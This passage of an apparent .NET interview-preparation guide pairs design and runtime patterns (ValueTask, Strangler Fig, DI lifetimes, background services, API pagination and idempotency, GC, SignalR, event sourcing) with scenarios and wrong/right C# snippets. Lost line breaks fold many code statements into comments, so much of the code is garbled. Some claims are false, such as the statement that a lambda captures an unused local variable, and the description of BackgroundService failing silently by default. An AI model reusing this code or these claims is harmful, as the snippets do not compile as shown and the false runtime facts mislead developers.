**WHY HERE: **Cache hits return synchronously. ValueTask avoids Task allocation on hot path. Write paths stay Task<T>.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
var vt1 = GetDataAsync(1); var vt2 = GetDataAsync(2);
// UNSAFE: ValueTask awaited // multiple times via WhenAll await Task.WhenAll(
vt1.AsTask(), vt2.AsTask()); // IValueTaskSource may recycle // between AsTask() and await. // Intermittent prod failures.
```

**✓ RIGHT**
```csharp
public ValueTask<Data> GetAsync(
int id) {
    if (_cache.TryGet(id, out var d))
    return new ValueTask<Data>(d);
    // Hot path: no allocation!
    return new ValueTask<Data>(
    LoadFromDbAsync(id));
    // Cold path: wraps Task
}
// Caller: await exactly once var data = await GetAsync(id); // Never store. Never WhenAll.
```

**WHAT BREAKS WITHOUT IT: **Double-await: undefined behavior. Task.WhenAll(vt1, vt2) unsafe. Compiles, passes tests, fails intermittently in prod.


# **MIGRATION & MODERNIZATION**

## **1. Strangler Fig Pattern**

**CONCEPT: **Incrementally replace legacy via routing facade. New features on new system. Old stays until migrated. No big-bang rewrite.

**SCENARIO: ***Legacy .NET 4.6 monolith, 200 endpoints. Management wants .NET 8 in 6 months. Dev proposes rewrite. Counter?*

**YOUR PROJECT: **iPaaS SOAP-to-REST + API Governance Platform

**WHY HERE: **SOAP-to-REST via APIM IS the Strangler Fig. APIM = facade. New consumers call REST, old call SOAP. Over time, SOAP decommissioned.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
// Big-bang rewrite plan // Month 1-6: rewrite 200 endpoints // Month 6: flip the switch // Reality: //
Month 3: legacy gets 5 patches //
Month 5: rewrite 60% done //
Month 6: demo missing features //
Month 8: still not done
```

**✓ RIGHT**
```csharp
// Strangler Fig via APIM // Week 1: APIM routes all to legacy // Week 2: /api/orders → new .NET 8 // Week 4: /api/inventory migrated // Legacy endpoints still work. // New features on .NET 8 only. // Old system shrinks over time. // APIM policy routes by path.
```

**WHAT BREAKS WITHOUT IT: **Full rewrite = 6 months zero features, massive regression. Strangler Fig: endpoint 1 on .NET 8 in week 2.


## **2. Branch by Abstraction**

**CONCEPT: **Interface over component being replaced. Old and new behind same interface. Switch via DI or feature flag.

**SCENARIO: ***Replacing legacy notification system. 15 services depend on it. How without flag day?*

**YOUR PROJECT: **HR Data Exposure Platform — ETL source migration

**WHY HERE: **Both old and new pipeline behind IHRDataSource. Feature flags control which. New fails? Flip flag.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public class ApprovalService {
    private readonly LegacyNotifier
    _notifier;
    public void Notify(Request r) {
        _notifier.SendLegacyEmail(r);
        // 15 services do this.
        // Replace? Change all 15.
        // Test all 15. Deploy all.
    }
}
```

**✓ RIGHT**
```csharp
public interface INotifier {
    Task NotifyAsync(Request r);
}
public class LegacyAdapter
: INotifier { ... }
public class ModernNotifier
: INotifier { ... }
// DI switch: if (flags.UseModern)
services.AddScoped
<INotifier, ModernNotifier>(); else
services.AddScoped
<INotifier, LegacyAdapter>(); // Rollback = flip flag.
```

**WHAT BREAKS WITHOUT IT: **Without abstraction: replace means changing 15 files. Bug? Roll back 15 changes. With abstraction: one DI change.


## **3. Blue-Green / Canary Deployment**

**CONCEPT: **Blue-Green: deploy to idle env, switch traffic. Canary: small % to new. Azure App Service deployment slots.

**SCENARIO: ***Deploy to staging slot, swap to prod. 5 min later, errors. Rollback process? Data lost during swap?*

**YOUR PROJECT: **Post Result Dashboard — Azure App Service

**WHY HERE: **Deployment slots: staging → warm up → swap. Key: slot settings don't swap.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
// appsettings.json {
    "ConnectionStrings": {
        "SqlDb": "Server=prod-sql..."
        // NOT marked as slot setting!
    }
}
// Swap: prod uses staging DB. // Users write to staging DB. // Swap back. Orders? Gone.
```

**✓ RIGHT**
```csharp
// Azure Portal: SqlDb marked as // "Deployment slot setting" ✓ // // Swap behavior: //
Prod slot keeps prod DB //
Staging slot keeps staging DB //
Only CODE swaps. // Rollback: swap back. Instant. // No data loss. // Users never hit wrong DB.
```

**WHAT BREAKS WITHOUT IT: **Unmarked slot settings = production points to staging DB. Users write there. Swap back = those writes lost.


# **DI LIFECYCLE MANAGEMENT**

## **1. Transient vs Scoped vs Singleton**

**CONCEPT: **Transient: new every injection. Scoped: one per HTTP request. Singleton: one for app. Choice = state sharing + thread safety.

**SCENARIO: ***Dev registers DbContext as Singleton 'for performance.' Works in dev. Two requests share it in prod. What happens?*

**YOUR PROJECT: **Post Result Dashboard + HR Data Exposure Platform

**WHY HERE: **DbContext is Scoped: not thread-safe. Each request gets own instance. Singleton = Change Tracker leaks across requests.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
services.AddSingleton<AppDbContext>(); // Request A loads Order #1 // Request B loads Order #2 // Same Change Tracker! // Request A SaveChanges: //
saves Order #1 AND #2 //
including B's half-done edits. // Data corruption. // Works in dev (one user). // Breaks in prod (concurrent).
```

**✓ RIGHT**
```csharp
services.AddDbContext<AppDbContext>(
o => o.UseSqlServer(connStr),
ServiceLifetime.Scoped); // Each HTTP request: //
own DbContext instance //
own Change Tracker //
own transaction scope //
disposed at request end // Thread-safe by isolation.
```

**WHAT BREAKS WITHOUT IT: **Request A's tracked entities in B's SaveChanges. Data corruption. Only surfaces under concurrent load.


## **2. Captive Dependency Anti-Pattern**

**CONCEPT: **Singleton depends on Scoped service. Scoped resolved once, held forever. DbContext disposed but still referenced.

**SCENARIO: ***Singleton cache takes IOrderRepo (Scoped). Works first request. Second: ObjectDisposedException. Why?*

**YOUR PROJECT: **Post Result Dashboard — DI architecture

**WHY HERE: **IHostedService (Singleton) depending on Scoped repo = DbContext dies after first scope.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public class CacheService // Singleton {
    private readonly IOrderRepo _repo;
    // ^ Scoped, held by Singleton
    public CacheService(IOrderRepo r)
    {
        _repo = r;
        // Repo's DbContext created once.
        // After first scope ends,
        // DbContext disposed.
        // Second call:
        // ObjectDisposedException
    }
}
```

**✓ RIGHT**
```csharp
public class CacheService // Singleton {
    private readonly IServiceScopeFactory
    _sf;
    public async Task<Order> GetAsync(
    int id)
    {
        using var scope = _sf.CreateScope();
        var repo = scope.ServiceProvider
        .GetRequiredService<IOrderRepo>();
        // Fresh scope, fresh DbContext.
        return await repo.GetAsync(id);
    }
}
```

**WHAT BREAKS WITHOUT IT: **Fix is NOT making repo Singleton. Fix: IServiceScopeFactory, new scope per operation.


## **3. Keyed / Named Services (.NET 8)**

**CONCEPT: **Multiple implementations, same interface, distinguished by key. [FromKeyedServices] in .NET 8.

**SCENARIO: ***INotifSender with Email, Slack, Teams. Dev injects EmailSender directly. Why does this break architecture?*

**YOUR PROJECT: **HR Data Exposure Platform — Multi-channel notifications

**WHY HERE: **Different approval stages needed different channels. Keyed services: interface + key selects implementation.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public class ApprovalController {
    private readonly EmailSender _email;
    // Coupled to concrete type.
    // Replace with SendGrid?
    //
    Change constructor.
    // Test with fake?
    //
    Change constructor. }
```

**✓ RIGHT**
```csharp
services.AddKeyedScoped
<INotifSender,EmailSender>("email"); services.AddKeyedScoped
<INotifSender,SlackSender>("slack");
public class ApprovalController {
    public ApprovalController(
    [FromKeyedServices("email")]
    INotifSender sender) { }
    // Interface. Key selects impl.
    // Test: register FakeSender
    //
    under "email" key. }
```

**WHAT BREAKS WITHOUT IT: **Concrete injection bypasses DI testability. Can't substitute fake without changing constructor.


# **BACKGROUND PROCESSING**

## **1. IHostedService Silent Failure**

**CONCEPT: **BackgroundService crash does NOT crash web host by default. Silent failure: system appears healthy but background work stopped.

**SCENARIO: ***BackgroundService throws. API keeps serving. Events stop flowing. No alerts. What went wrong?*

**YOUR PROJECT: **HR Data Exposure Platform + Post Result Dashboard

**WHY HERE: **Before .NET 6, unhandled exception in ExecuteAsync silently swallowed. Setting StopHost makes crash visible.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public class OutboxPoller
: BackgroundService {
    protected override async Task
    ExecuteAsync(CancellationToken ct)
    {
        while (!ct.IsCancellationRequested)
        {
            var msgs = await _repo
            .GetUnpublished();
            foreach (var m in msgs)
            await _bus.Publish(m);
            // Unhandled exception?
            // Service dies silently.
            // API still healthy.
            // No one knows.
        }
    }
}
```

**✓ RIGHT**
```csharp
services.Configure<HostOptions>(o =>
o.BackgroundServiceExceptionBehavior
= BackgroundServiceExceptionBehavior
.StopHost);
protected override async Task
ExecuteAsync(CancellationToken ct) {
    while (!ct.IsCancellationRequested)
    {
        try {
            await PollAndPublish();
        } catch (Exception ex) {
            _logger.LogCritical(ex, "...");
            _health.SetDegraded();
            await Task.Delay(30_000, ct);
        }
    }
}
```

**WHAT BREAKS WITHOUT IT: **Most dangerous mode: system looks healthy but outbox messages pile up, events never reach consumers. Hours unnoticed.


## **2. Queue-Based Load Leveling**

**CONCEPT: **Queue between API and processor. API enqueues fast, returns 202. Processor dequeues at own pace. Absorbs spikes.

**SCENARIO: ***Report generation 30s. 1000 requests in 10s. Without queue, thread pool?*

**YOUR PROJECT: **Post Result Dashboard — Background report generation

**WHY HERE: **API writes to queue, returns 202 with polling URL. Workers process at controlled rate. Thread pool free.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
[HttpPost("reports")] public async Task<IActionResult>
Generate(ReportRequest req) {
    var report = await _service
    .GenerateReport(req);
    // Blocks thread 30 seconds.
    // 100 concurrent = threads gone.
    // Dashboard dead.
    return File(report, "app/pdf");
}
```

**✓ RIGHT**
```csharp
[HttpPost("reports")] public async Task<IActionResult>
Generate(ReportRequest req) {
    var jobId = Guid.NewGuid();
    await _queue.EnqueueAsync(
    new ReportJob(jobId, req));
    return Accepted(
    $"/reports/{jobId}/status");
}
// Returns immediately. // Queue absorbs 1000 requests. // Workers process at own pace.
```

**WHAT BREAKS WITHOUT IT: **Without queue: 1000 × 30s = 30K thread-seconds. Pool has ~100 threads. All blocked. Dashboard GETs queue behind reports.


## **3. Competing Consumers**

**CONCEPT: **Multiple consumers read from same queue. Each message to one consumer. Service Bus sessions ensure ordered processing per entity.

**SCENARIO: ***3 consumers. Two events for same approval out of order. Consumer A processes second before B finishes first. Fix?*

**YOUR PROJECT: **HR Data Exposure Platform — Service Bus consumers

**WHY HERE: **Multiple instances consuming. Sessions ensure all messages for same approval go to same consumer.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
var processor = client
.CreateProcessor("approvals"); processor.ProcessMessageAsync +=
async (args) => {
    var evt = Deserialize(
    args.Message);
    await Handle(evt);
    // Instance A: AllCompleted
    // Instance B: StepApproved
    // A first: access granted
    // Audit trail: incomplete
};
```

**✓ RIGHT**
```csharp
var processor = client
.CreateSessionProcessor(
"approvals"); // SessionId = ApprovalRequestId processor.ProcessMessageAsync +=
async (args) => {
    // All messages for Request=123
    // go to SAME consumer instance.
    // Processed in order:
    //
    1. StepApproved
    //
    2. AllCompleted
    // Audit trail: complete.
    await Handle(
    Deserialize(args.Message));
};
```

**WHAT BREAKS WITHOUT IT: **Without sessions: 'AllCompleted' grants access before 'StepApproved' updates trail. Incomplete audit.


# **API DESIGN PATTERNS**

## **1. API Versioning**

**CONCEPT: **URL path (/v1/), query string, or header. URL simplest. Breaking changes need new version; additive don't.

**SCENARIO: ***50 consumers. Rename 'userName' to 'fullName.' 20 can migrate now, 30 need 6 months. How?*

**YOUR PROJECT: **API Governance Platform — 200+ APIs

**WHY HERE: **URL path versioning via APIM. Old on v1, new on v2. APIM transformation maps v1 fields internally.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
[HttpGet("users/{id}")] public UserDto Get(int id) =>
new() { FullName = user.Name }; // Renamed from userName. // 30 consumers expect userName. // All break on Monday.
```

**✓ RIGHT**
```csharp
[ApiVersion("1.0")] [Route("v{v:apiVersion}/users")] public class UsersV1 {
    [HttpGet("{id}")]
    public UserV1Dto Get(int id)
    => new() { UserName = user.Name };
} [ApiVersion("2.0")] [Route("v{v:apiVersion}/users")] public class UsersV2 {
    [HttpGet("{id}")]
    public UserV2Dto Get(int id)
    => new() { FullName = user.Name };
}
// Both live. Migrate slowly.
```

**WHAT BREAKS WITHOUT IT: **Without versioning, rename breaks all 50 simultaneously. 30 don't update. Monday: 30 broken integrations.


## **2. Cursor-Based Pagination**

**CONCEPT: **Offset: skip N, take M — breaks with inserts. Cursor: start after specific item — stable under writes.

**SCENARIO: ***Offset pagination. 100 inserts while user paginates. Sees duplicates, misses records. Why?*

**YOUR PROJECT: **HR Data Exposure Platform — OData with 15K vendors

**WHY HERE: **15K vendors querying while ETL inserts. Cursor provides stable window.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
[HttpGet("employees")] public async Task<IActionResult> Get(
int page = 1, int size = 20) {
    var data = await _ctx.Employees
    .OrderBy(e => e.Id)
    .Skip((page-1)*size)
    .Take(size).ToListAsync();
    // 100 inserts between pages?
    // Duplicates + missed records.
}
```

**✓ RIGHT**
```csharp
[HttpGet("employees")] public async Task<IActionResult> Get(
int? afterId = null, int size = 20) {
    var q = _ctx.Employees
    .OrderBy(e => e.Id);
    if (afterId.HasValue)
    q = q.Where(e => e.Id > afterId);
    var data = await q.Take(size)
    .ToListAsync();
    return Ok(new { data,
        nextCursor = data.Last()?.Id });
    // Inserts don't shift window.
}
```

**WHAT BREAKS WITHOUT IT: **Offset + inserts = phantom reads and missed records. In HR, missing employees from compliance query = audit failure.


## **3. Idempotency Keys for POST**

**CONCEPT: **Client sends unique key. Server stores key + response. Same key = return stored response. Prevents duplicates.

**SCENARIO: ***User clicks 'Submit' twice. Two orders. Charged twice. Fix?*

**YOUR PROJECT: **HR Data Exposure Platform — Approval submission

**WHY HERE: **Approval requests duplicated on slow network. Idempotency key in Redis detects duplicates.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
[HttpPost("orders")] public async Task<IActionResult>
Place(OrderDto dto) {
    var order = Order.Create(dto);
    await _repo.SaveAsync(order);
    await _payment.ChargeAsync(order);
    return Created(...);
    // User clicks twice?
    // Two orders. Two charges.
}
```

**✓ RIGHT**
```csharp
[HttpPost("orders")] public async Task<IActionResult>
Place(OrderDto dto,
[FromHeader(Name="Idempotency-Key")]
string key) {
    var existing = await _cache
    .GetAsync<OrderResult>(key);
    if (existing != null)
    return Ok(existing);
    var order = Order.Create(dto);
    await _repo.SaveAsync(order);
    await _cache.SetAsync(key, order,
    TimeSpan.FromHours(24));
    return Created(...);
}
```

**WHAT BREAKS WITHOUT IT: **Without: every retry creates new record. TTL too short: retry after expiry goes through. Too long: Redis grows.


## **4. ETag for Conditional Requests**

**CONCEPT: **Server returns ETag. Client sends If-None-Match. Unchanged = 304 (no body). Saves bandwidth and serialization.

**SCENARIO: ***5000 users refresh every 30s. Data changes once/hour. Without ETags, bandwidth? With?*

**YOUR PROJECT: **Post Result Dashboard — 50K concurrent

**WHY HERE: **Dashboard data changed rarely but requested constantly. 5000 × 30s × 304 (~1KB) vs 5000 × 30s × 50KB.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
[HttpGet("results/{id}")] public async Task<IActionResult>
Get(int id) {
    var data = await _repo.GetAsync(id);
    return Ok(data);
    // 5000 × 30s × 50KB
    // = 8.3 GB/hour
    // Data changed ONCE this hour.
}
```

**✓ RIGHT**
```csharp
[HttpGet("results/{id}")] public async Task<IActionResult>
Get(int id) {
    var data = await _repo.GetAsync(id);
    var etag = $"\\"{data.Version}\\"";
    if (Request.Headers.IfNoneMatch
    .ToString() == etag)
    return StatusCode(304);
    Response.Headers.ETag = etag;
    return Ok(data);
}
// 5000 × 30s × 304 = 167 MB/hr // 98% bandwidth reduction.
```

**WHAT BREAKS WITHOUT IT: **ETag computation must be cheaper than serialization. Efficient: use DB version, not content hash.


# **.NET INTERNALS**

## **1. Span<T> and Memory<T>**

**CONCEPT: **Span: ref struct, stack-only, zero-copy slicing. Can't be in async, fields, closures. Memory: heap-safe sibling for async.

**SCENARIO: ***Dev uses Span<byte> in async method. Doesn't compile. Switches to byte[] substring. Performance cost?*

**YOUR PROJECT: **Post Result Dashboard — JSON parsing, high-concurrency

**WHY HERE: **System.Text.Json uses Span internally. Understanding Span explains why STJ is faster than Newtonsoft.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public string ParseName(
byte[] json, int start, int len) {
    var slice = new byte[len];
    Array.Copy(json, start, slice,
    0, len);
    return Encoding.UTF8
    .GetString(slice);
    // Allocates new array + copies.
    // 50K req × 10KB = 500MB garbage.
}
```

**✓ RIGHT**
```csharp
public string ParseName(
ReadOnlySpan<byte> json,
int start, int len) {
    var slice = json.Slice(start, len);
    return Encoding.UTF8
    .GetString(slice);
    // No allocation, no copy.
    // Near-zero GC.
}
// Async? Use Memory<byte> instead.
```

**WHAT BREAKS WITHOUT IT: **byte[] substring: O(n) allocation+copy. Span.Slice: O(1), zero alloc. At 50K × 10KB = 500MB garbage vs near-zero.


## **2. Closure Memory Leaks**

**CONCEPT: **Closure captures variables from enclosing scope. Long-lived closure prevents GC. Compiler captures ALL variables in same scope into one class.

**SCENARIO: ***You diagnosed a LINQ closure memory leak via memory dump in the Post Result Dashboard. Walk through how.*

**YOUR PROJECT: **Post Result Dashboard — Memory dump analysis (from resume)

**WHY HERE: **LINQ closure captured reference to large object. Delegate stored long-lived. Memory dump showed GC root chain.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public void Register() {
    var largeList = LoadData(); // 50MB
    var config = LoadConfig();
    _eventBus.Subscribe(evt => {
        Process(evt, config);
    });
    // Lambda captures BOTH variables
    // (same scope = same closure).
    // largeList held forever.
    // 50MB never collected.
}
```

**✓ RIGHT**
```csharp
public void Register() {
    var config = LoadConfig();
    RegisterHandler(config);
}
private void RegisterHandler(
Config config) {
    _eventBus.Subscribe(evt => {
        Process(evt, config);
    });
    // Separate scope: only config
    // captured. largeList not in
    // this scope. GC can collect it.
}
```

**WHAT BREAKS WITHOUT IT: **Lambda using 'x' and another using 'y' in same method = both captured. Long-lived ref to either keeps both alive.


## **3. System.Text.Json vs Newtonsoft**

**CONCEPT: **STJ: allocation-free via Span. Source generators eliminate reflection. 2-5x faster. Newtonsoft: reflection, string alloc, memory buffer.

**SCENARIO: ***50KB at 50K req/s with Newtonsoft. High Gen2. Why does STJ source generators help? Migration breaks?*

**YOUR PROJECT: **Post Result Dashboard — API serialization

**WHY HERE: **Newtonsoft: UTF-16 strings, reflection. STJ: direct UTF-8 stream, source generators compile-time.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
var json = JsonConvert
.SerializeObject(data); // 1. Reflection: find properties // 2. Allocate UTF-16 string // 3. Buffer entire response // 4. Convert to UTF-8 for HTTP // 50K × 50KB = heavy GC // Handles circular refs, // private setters, comments.
```

**✓ RIGHT**
```csharp
[JsonSerializable(typeof(ExamResult))] public partial class AppJsonCtx
: JsonSerializerContext { }
services.ConfigureHttpJsonOptions(
o => o.SerializerOptions
.TypeInfoResolver =
AppJsonCtx.Default); // No reflection at runtime. // Direct UTF-8 stream output. // 2-5x fewer allocations. // BUT: test ALL DTOs for compat.
```

**WHAT BREAKS WITHOUT IT: **Newtonsoft handles circular refs (STJ throws). Newtonsoft deserializes to private setters (STJ doesn't). Comments break STJ. Test every DTO.


## **4. GC Generations and LOH**

**CONCEPT: **Gen0: fast. Gen2: expensive, freezes threads. LOH: >=85KB, collected with Gen2, not compacted by default. ArrayPool avoids LOH.

**SCENARIO: ***API allocates 100KB arrays. Memory climbs. Gen0 low. What's happening?*

**YOUR PROJECT: **Post Result Dashboard — 50K concurrent

**WHY HERE: **100KB > 85KB = LOH. Collected only with Gen2 (expensive). Without ArrayPool, each request creates LOH object.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
var buffer = new byte[102400]; // > 85KB = LOH allocation // LOH collected with Gen2 only // Gen2 = full GC = freeze threads // 50K req × 100KB: //
LOH fills fast //
Gen2 every few seconds //
P99 latency spikes
```

**✓ RIGHT**
```csharp
var buf = ArrayPool<byte>
.Shared.Rent(102400); try {
    Process(buf.AsSpan(0, 102400));
} finally {
    ArrayPool<byte>.Shared.Return(buf);
}
// Same buffer reused. // No LOH allocation. // No Gen2 pressure. // Stable P99 latency.
```

**WHAT BREAKS WITHOUT IT: **LOH not compacted: different-sized allocs = fragmentation. Memory grows despite 'enough' free space.


# **REAL-TIME COMMUNICATION**

## **1. SignalR Scaling with Backplane**

**CONCEPT: **Connections are per-server. Multiple instances = connections split. Backplane (Redis, Azure SignalR Service) forwards across instances.

**SCENARIO: ***5000 clients on 3 instances. Update on Instance 1. Only Instance 1 clients see it. Why? Fix?*

**YOUR PROJECT: **Post Result Dashboard + iCafe (SignalR in boilerplate)

**WHY HERE: **Connections in-memory per server. Redis backplane bridges instances.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
services.AddSignalR(); // Instance 1: 2000 connections // Instance 2: 1500 connections // Instance 3: 1500 connections // Update on Instance 1: //
Only 2000 notified. //
3000 see stale data. // No error. No log. Silent.
```

**✓ RIGHT**
```csharp
services.AddSignalR()
.AddStackExchangeRedis(
connectionString,
o => o.Configuration
.ChannelPrefix =
RedisChannel.Literal("app")); // Or: Azure SignalR Service // All 3 instances share messages. // All 5000 clients notified.
```

**WHAT BREAKS WITHOUT IT: **Without backplane, scaling breaks real-time silently. 2 of 3 users don't get updates. Undetectable in single-instance testing.


## **2. SSE vs WebSocket vs Long Polling**

**CONCEPT: **WebSocket: full-duplex. SSE: server→client only, simpler. Long Polling: highest latency. SignalR negotiates automatically.

**SCENARIO: ***Dashboard needs live updates (server→client). Dev picks WebSocket. Corporate proxy blocks it. What happened?*

**YOUR PROJECT: **Video Streaming Platform + Post Result Dashboard

**WHY HERE: **Transcoding progress: server→client only. SSE sufficient. SignalR's transport negotiation handles proxy automatically.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
var ws = new WebSocket(
'wss://api.example.com/live'); ws.onmessage = (e) =>
update(e.data); // Corporate proxy blocks WS. // Connection fails silently. // No updates. Stale dashboard.
```

**✓ RIGHT**
```csharp
const conn = new signalR
.HubConnectionBuilder()
.withUrl('/live', {
    transport:
    signalR.HttpTransportType
    .WebSockets |
    signalR.HttpTransportType
    .ServerSentEvents |
    signalR.HttpTransportType
    .LongPolling
})
.withAutomaticReconnect()
.build(); // Tries WS → SSE → Polling. // Works through any proxy.
```

**WHAT BREAKS WITHOUT IT: **WebSocket behind non-supporting proxy = failure. Without fallback, feature broken for corporate users.


# **EVENT SOURCING (WOLTERS KLUWER)**

## **1. Store Events, Not State**

**CONCEPT: **Store sequence of events, not current state. Current state = replay events. Append-only. Every change is immutable event.

**SCENARIO: ***Audit needs exact state at any time. Dev suggests CreatedDate/ModifiedDate. Why insufficient?*

**YOUR PROJECT: **HR Data Exposure Platform — Compliance (Wolters Kluwer framing)

**WHY HERE: **CreatedDate/ModifiedDate = only latest state. Event Sourcing stores every transition.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public class Approval {
    public string Status { get; set;
    }
    public DateTime ModifiedDate { get;
    }
    // "What was status at 2:15 PM?"
    // No idea. Only current state.
    // Created + Modified =
    // 2 snapshots out of 50 changes.
}
```

**✓ RIGHT**
```csharp
public class ApprovalAggregate {
    private readonly List<DomainEvent>
    _changes = new();
    public void Approve(string approver)
    {
        Apply(new StepApproved(
        approver, DateTime.UtcNow));
    }
}
// Replay to any point: var state = events
.Where(e => e.Timestamp <= target)
.Aggregate(new Approval(),
(s, e) => s.Apply(e));
```

**WHAT BREAKS WITHOUT IT: **Without ES, 'state at 2:15 PM March 3rd?' needs DB snapshots (expensive). With ES, replay to timestamp.


## **2. Event Store + Projections**

**CONCEPT: **Event Store: append-only source of truth. Projections: materialized views from events. Rebuildable: drop and replay.

**SCENARIO: ***10M events. New compliance report needed that didn't exist when built. Traditional DB = backfill. Event Sourcing?*

**YOUR PROJECT: **HR Data Exposure Platform — Audit and compliance

**WHY HERE: **New report = new projection handler. Replay events. Report populated. No migration, no backfill.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
// Traditional: need historical data // Step 1: Write migration script // Step 2: Backfill from... where? //
Data wasn't captured. // Step 3: Accept historical //
data is lost. // Step 4: Report only works for //
data after migration date.
```

**✓ RIGHT**
```csharp
// Event Sourcing: new projection public class ComplianceProjection
: IEventHandler<StepApproved>,
IEventHandler<AccessGranted> {
    public Task Handle(StepApproved e)
    => BuildReportData(e);
} await _projector.Rebuild(
new ComplianceProjection(),
since: DateTime.UtcNow
.AddDays(-90)); // Full history. Nothing lost.
```

**WHAT BREAKS WITHOUT IT: **Rebuild time: 100M events takes hours without snapshots. Snapshots = periodic checkpoints.


## **3. Event Versioning / Schema Evolution**

**CONCEPT: **Events immutable forever. Schema changes: upcasting (transform old on read), new event type (V2), weak schema. Can't modify stored events.

**SCENARIO: ***2M OrderCreated with 'customerName.' Need 'firstName' + 'lastName.' Can't change stored events. Options?*

**YOUR PROJECT: **Relevant to Wolters Kluwer and DDD systems

**WHY HERE: **In compliance, events are legal record. Upcasting transforms old events on read without modifying stored data.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public record OrderCreated(
string CustomerId,
string FirstName,
// NEW
string LastName);
// NEW // Old events have CustomerName, // not FirstName/LastName. // Replay fails: //
JsonException: missing field // 2M events can't load. // All projections broken.
```

**✓ RIGHT**
```csharp
public class OrderCreatedUpcaster
: IEventUpcaster<OrderCreated> {
    public OrderCreated Upcast(
    JsonElement raw, int version)
    {
        if (version == 1) {
            var name = raw
            .GetProperty("CustomerName")
            .GetString();
            var parts = name.Split(' ');
            return new OrderCreated(
            raw.GetProperty("CustomerId")
            .GetString(),
            parts[0],
            parts.Length > 1
            ? parts[1] : "");
        }
        return Deserialize(raw);
    }
}
// Old events transformed on read.
```

**WHAT BREAKS WITHOUT IT: **Mandatory new field breaks all replay. Projection requires field old events don't have. Without upcasters, can't rebuild projections.


# **QUICK REFERENCE: PATTERN → PROJECT MAPPING**

| **Pattern** | **Project** | **Key Failure Mode** |
| - | - | - |
| **Single Responsibility Principle (SRP)** | Post Result Dashboard — Clean Architecture | Without SRP, a report PDF format change forces redeployment of the comparison engine. At 50K concurrent, redeploying for... |
| **Open/Closed Principle (OCP)** | Post Result Dashboard — Report Generation | Adding HTML export means touching 12 files. Every format change risks breaking PDF. Merge conflict factory.... |
| **Liskov Substitution Principle (LSP)** | HR Data Exposure Platform — Repositories | Runtime exceptions when generic service calls IRepository<T>.Add(). Only surfaces in specific workflow paths — passes ha... |
| **Interface Segregation Principle (ISP)** | Configurable HR Data Exposure Platform | Adding Teams forces recompilation of every service referencing the fat interface, even email-only services.... |
| **Dependency Inversion Principle (DIP)** | Post Result Dashboard — Clean Architecture layers | EF Core 6→8 upgrade touches business rule code. Blast radius is wrong.... |
| **Clean Architecture** | Post Result Dashboard | Without it, Redis caching change risks breaking exam comparison logic. Can't redeploy entire system for a caching policy... |
| **API Gateway Pattern (APIM)** | API Governance Platform + HR Data Exposure Platform | Business logic in APIM: untestable, invisible to monitoring, shadow codebase only infra team understands.... |
| **OData for Configurable Querying** | HR Data Exposure Platform | Unrestricted OData = SQL injection via query composition. One vendor query can bring down DB for all 15,000.... |
| **Microservices vs Modular Monolith** | HR Data Exposure Platform — Bounded Contexts | Premature microservices = distributed monolith. All the latency and failure handling, none of the scalability benefits.... |
| **Aggregate & Aggregate Root** | HR Data Exposure Platform — DDD modeling | Direct access bypasses business rules. In HR, this means unauthorized data exposure. Fix: no repo for ApprovalStep.... |
| **Bounded Context** | HR Data Exposure Platform — Vendor, Approval, Compliance | Compliance adds mandatory 'LastAuditDate', Vendor migrations break. Both teams coordinate deployments around shared sche... |
| **Domain Events (In-Process vs Cross-Boundary)** | HR Data Exposure Platform + Material & Customer Backend | Read model via broker = eventually consistent within own context. User approves, refreshes, sees old status. Within same... |
| **Repository Pattern** | Post Result Dashboard + HR Data Exposure Platform | IQueryable lets callers chain .Include(), .AsNoTracking(). Domain depends on EF Core LINQ translation. Swap to Cosmos = ... |
| **Value Objects** | HR Data Exposure Platform — Domain modeling | Without VOs, 'email is valid' in 5 places. Rule changes, 3 updated. 2 missed silently reject valid emails.... |
| **Anti-Corruption Layer (ACL)** | HR Data Exposure Platform — ETL | Without ACL, Workday field rename cascades through domain, service layer, API contracts. Every external system's instabi... |
| **Unit of Work (EF Core SaveChangesAsync)** | Post Result Dashboard — EF Core with Clean Architecture | 100 SaveChanges = 100 connection leases. Under 50K concurrent, default pool of 100 exhausts. TimeoutException, not SqlEx... |
| **CQRS (Command Query Responsibility Segregation)** | Post Result Dashboard — Comparison reports | Without CQRS in high-read system, every read goes through full domain model with Change Tracker overhead.... |
| **Outbox Pattern** | HR Data Exposure Platform + Material & Customer Backend | Separate transactions: approval committed but no event published. Audit failure.... |
| **Change Tracker Awareness** | Post Result Dashboard — 50K concurrent requests | Without AsNoTracking on reads, every dashboard view allocates entity snapshots never used for writes. GC pressure under ... |
| **Connection Pool Management** | Post Result Dashboard — 50K concurrent design | Sync-over-async blocks ThreadPool thread while holding connection. Both pools exhaust simultaneously. System deadlocks.... |
| **Retry with Exponential Backoff** | Order Reconciliation iPaaS (FMCG Client) | Retrying non-transient = self-inflicted DDoS. 20% 400s × 3 retries = 60% more traffic. Without jitter, thundering herd.... |
| **Circuit Breaker** | Material & Customer Backend — Service Bus integration | Without CB, each retry holds thread for full timeout. 100 requests × 30s = 100 threads blocked. Cascade failure.... |
| **Dead Letter Queue (DLQ) Handling** | Video Streaming Platform — Service Bus/DLQ processing | Unmonitored DLQ = silent data loss. Each message is a video missing or approval event never processed.... |
| **Saga Pattern (Choreography vs Orchestration)** | Material & Customer Backend + HR Data Exposure Platform | Choreography without compensating events = permanent inconsistency.... |
